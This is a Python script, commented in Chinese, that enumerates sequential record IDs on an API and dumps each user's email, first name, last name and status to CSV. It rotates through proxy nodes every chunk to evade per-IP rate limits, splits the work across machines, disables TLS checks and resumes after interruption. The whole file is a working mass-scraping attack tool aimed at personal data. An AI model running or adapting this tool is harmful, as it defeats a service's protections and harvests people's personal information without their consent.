#!/usr/bin/env python3
"""数字 ID API 批量抓取 —— 分块 + 节点轮换 + 404 语义 + 断点续跑

适用：目标把数据挂在 /api/<res>/{id}，id 连号可枚举，量大到会被按 IP 限流。
不适用：接口支持分页/批量（先找 bulk 端点，别一条条拉）。

跑法（每台机器一份，range 不重叠）：
    NODES_FROM=0   NODES_TO=160   python3 chunked_dump_rotation.py 1      130000 out1.csv
    NODES_FROM=160 NODES_TO=330   python3 chunked_dump_rotation.py 130001 250000 out2.csv

必改常量只在顶部 CONFIG 段。产出 out.csv + out.csv.404（确认不存在的 id，永不重跑）。
依赖：requests；出口为 mihomo（mixed-port + external-controller 可切换节点）。
"""
import csv, os, sys, time, threading, queue, requests, urllib3
urllib3.disable_warnings()

# ---------------- CONFIG ----------------
BASE     = "https://api.example.com/v1/items/"
HEADERS  = {"User-Agent": "App/1.0 (Android)"}
FIELDS   = ["id", "uuid", "email", "firstname", "lastname",
            "status", "created_at", "updated_at"]          # 对应 json data 里的键
PROXY    = os.environ.get("DUMP_PROXY", "http://127.0.0.1:7890")
MIHOMO   = os.environ.get("MIHOMO_API", "http://127.0.0.1:9090")
GROUP    = os.environ.get("MIHOMO_GROUP", "🚀 节点选择")
CHUNK    = int(os.environ.get("CHUNK", 2000))   # 每块换一次节点；小机器别超过 2000
CONC     = int(os.environ.get("CONC", 10))      # 1–2G 机器 8–10；32 会把内核 OOM 触发成 exit -9
PROBE_ID = int(os.environ.get("PROBE_ID", 3))    # 已知存在的 id，做健康探测
# ----------------------------------------

A, B, OUT = int(sys.argv[1]), int(sys.argv[2]), sys.argv[3]
PX = {"http": PROXY, "https": PROXY}
lock = threading.Lock()
st = {"hit": 0, "absent": 0, "err": 0}
BAD = set()


def load(path):
    s = set()
    if not os.path.exists(path):
        return s
    with open(path, encoding="utf-8", errors="ignore") as f:
        for line in f:
            v = line.split(",", 1)[0]
            if v.isdigit():
                s.add(int(v))
    return s


def nodes():
    p = requests.get(f"{MIHOMO}/proxies", timeout=8).json()["proxies"][GROUP]
    alln = [n for n in p["all"] if n not in (GROUP, "DIRECT", "REJECT", "GLOBAL")]
    return alln, p.get("now")


def switch(name):
    requests.put(f"{MIHOMO}/proxies/{requests.utils.quote(GROUP)}",
                 json={"name": name}, timeout=8)


def probe():
    """3 次探测全 200 才算这个节点能用。只测 1 个 id 会被 edge 缓存骗过。"""
    ok = 0
    for i in (PROBE_ID, PROBE_ID + 1, PROBE_ID + 1000):
        try:
            r = requests.get(BASE + str(i), proxies=PX, timeout=10,
                             verify=False, headers=HEADERS)
            if r.status_code == 200 and '"' in r.text and len(r.text) > 60:
                ok += 1
        except Exception:
            pass
    return ok


def fetch(i):
    """返回 (kind, row)。kind: hit / absent / err"""
    code = -1
    r = None
    for _ in range(2):
        try:
            r = requests.get(BASE + str(i), proxies=PX, timeout=20,
                             verify=False, headers=HEADERS)
            code = r.status_code
            if code in (200, 404):
                break
        except Exception:
            code = -1
        time.sleep(0.8)
    if code == 200:
        try:
            x = r.json().get("data") or {}
            if isinstance(x, dict) and x.get(FIELDS[2]):
                return "hit", [x.get(k, "") for k in FIELDS]
            return "absent", None
        except Exception:
            return "err", None
    if code == 404:
        return "absent", None          # 空号：id 空间有洞，不是节点坏了
    return "err", None


def main():
    done, absent = load(OUT), load(OUT + ".404")
    if not os.path.exists(OUT):
        with open(OUT, "w", encoding="utf-8", newline="") as f:
            csv.writer(f).writerow(FIELDS)
    todo = [i for i in range(A, B + 1) if i not in done and i not in absent]
    print(f"[{A}-{B}] 待抓 {len(todo)}", flush=True)

    alln, cur = nodes()
    nf, nt = int(os.environ.get("NODES_FROM", 0)), int(os.environ.get("NODES_TO", len(alln)))
    pool = alln[nf:nt]                     # 每台机器切不同片，别互相踩同一批 IP
    idx = pool.index(cur) if cur in pool else -1

    q = queue.Queue()
    for i in todo:
        q.put(i)

    def worker(local_bad):
        s = requests.Session()
        s.proxies = PX
        s.headers.update(HEADERS)
        f = open(OUT, "a", encoding="utf-8", newline="")
        nfe = open(OUT + ".404", "a", encoding="utf-8")
        w = csv.writer(f)
        while True:
            try:
                i = q.get_nowait()
            except queue.Empty:
                return
            kind, row = fetch(i)
            with lock:
                if kind == "hit":
                    w.writerow(row); f.flush(); st["hit"] += 1
                elif kind == "absent":
                    nfe.write(f"{i}\n"); nfe.flush(); st["absent"] += 1
                else:
                    st["err"] += 1

    t0 = time.time()
    while not q.empty():
        # 每块换一个健康节点
        node = None
        for _ in range(len(pool)):
            idx = (idx + 1) % len(pool)
            cand = pool[idx]
            if cand in BAD:
                continue
            switch(cand); time.sleep(1.0)
            if probe() == 3:
                node = cand
                break
            BAD.add(cand)
            print(f"  节点 {cand} 不健康，换", flush=True)
        if not node:
            print("无健康节点，退出（已抓的都在 CSV 里，可续跑）", flush=True)
            return
        print(f"--- 节点 {node} 起跑", flush=True)
        ts = [threading.Thread(target=worker, args=(BAD,), daemon=True) for _ in range(CONC)]
        for t in ts:
            t.start()
        deadline = time.time() + (CHUNK / max(1, CONC)) * 8
        # 死节点早退：只靠 deadline 兜底会把一块拖到 1–2/s，白等几十分钟
        while any(t.is_alive() for t in ts):
            time.sleep(5)
            if st["err"] > 120 and st["err"] > st["hit"] * 2:
                print("  ABORT：节点不可用，整块换节点重跑", flush=True)
                BAD.add(node)
                break
            if time.time() > deadline:
                break
        # 线程卡死就放掉，靠 CSV 断点续
        n = st["hit"] + st["absent"] + st["err"]
        print(f"[{time.strftime('%H:%M:%S')}] hit={st['hit']} absent={st['absent']} "
              f"err={st['err']} {n / max(1, time.time() - t0):.1f}/s", flush=True)
    print("DONE", st, f"{time.time() - t0:.0f}s", flush=True)


if __name__ == "__main__":
    main()
